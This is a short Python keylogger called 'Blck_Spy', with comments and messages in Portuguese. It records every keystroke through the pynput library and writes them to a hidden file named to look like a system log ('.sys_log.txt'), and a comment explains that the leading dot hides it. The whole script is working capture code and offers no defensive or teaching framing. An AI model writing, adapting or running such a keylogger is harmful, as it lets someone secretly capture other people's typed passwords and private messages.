import os
from pynput.keyboard import Key, Listener


BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_FILE = os.path.join(BASE_DIR, ".sys_log.txt") # O ponto no início torna o arquivo oculto no Linux

print("[*] Blck_Spy iniciado... Capturando teclas. (Pressione Ctrl+C para parar)")

def ao_pressionar(tecla):
    conteudo = ""
    
    try:
     
        conteudo = str(tecla.char)
    except AttributeError:
        
        mapeamento = {
            Key.space: " [ESPAÇO] ",
            Key.enter: "\n[ENTER]\n",
            Key.backspace: " [DEL] ",
            Key.tab: " [TAB] ",
            Key.caps_lock: " [CAPS] ",
            Key.esc: " [ESC] "
        }
        conteudo = mapeamento.get(tecla, f" [{str(tecla)}] ")

    
    with open(LOG_FILE, "a") as log:
        log.write(conteudo)


with Listener(on_press=ao_pressionar) as ouvinte:
    ouvinte.join()